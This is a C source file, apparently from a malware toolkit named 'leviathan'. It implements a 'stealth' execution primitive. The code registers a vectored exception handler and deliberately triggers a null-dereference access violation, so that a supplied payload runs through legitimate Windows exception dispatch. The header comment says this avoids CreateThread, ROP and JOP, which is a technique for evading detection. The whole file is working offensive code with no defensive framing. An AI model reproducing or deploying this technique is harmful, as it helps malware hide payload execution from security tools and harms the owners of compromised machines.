#include "../include/leviathan.h"
/*
 * eh_frame_abuse.c — build a fake exception frame stack (VectoredHandler
 * chain entry) that points into our payload. Triggering a controlled #PF
 * or int3 routes execution through legitimate exception dispatch — no
 * CreateThread, no ROP, no JOP.
 */
static void(*lv_eh_payload)(void*)=0;
static void*lv_eh_ctx=0;
static LONG CALLBACK lv_eh_handler(EXCEPTION_POINTERS*ep){
 if(ep->ExceptionRecord->ExceptionCode==0xC0000005){/* ACCESS_VIOLATION — our trap */
  /* route to payload, never returns */
  if(lv_eh_payload){lv_eh_payload(lv_eh_ctx);}
  ep->ContextRecord->EFlags|=0x10000;/* RF */
  return -1;
 }
 return 0;
}
void lv_stealth5_eh_arm(void*payload,void*ctx){
 lv_eh_payload=payload;lv_eh_ctx=ctx;
 AddVectoredExceptionHandler(1,(PVECTORED_EXCEPTION_HANDLER)lv_eh_handler);
}
void lv_stealth5_eh_trigger(void){
 /* controlled #PF via NULL deref */
 *(volatile int*)0;
}
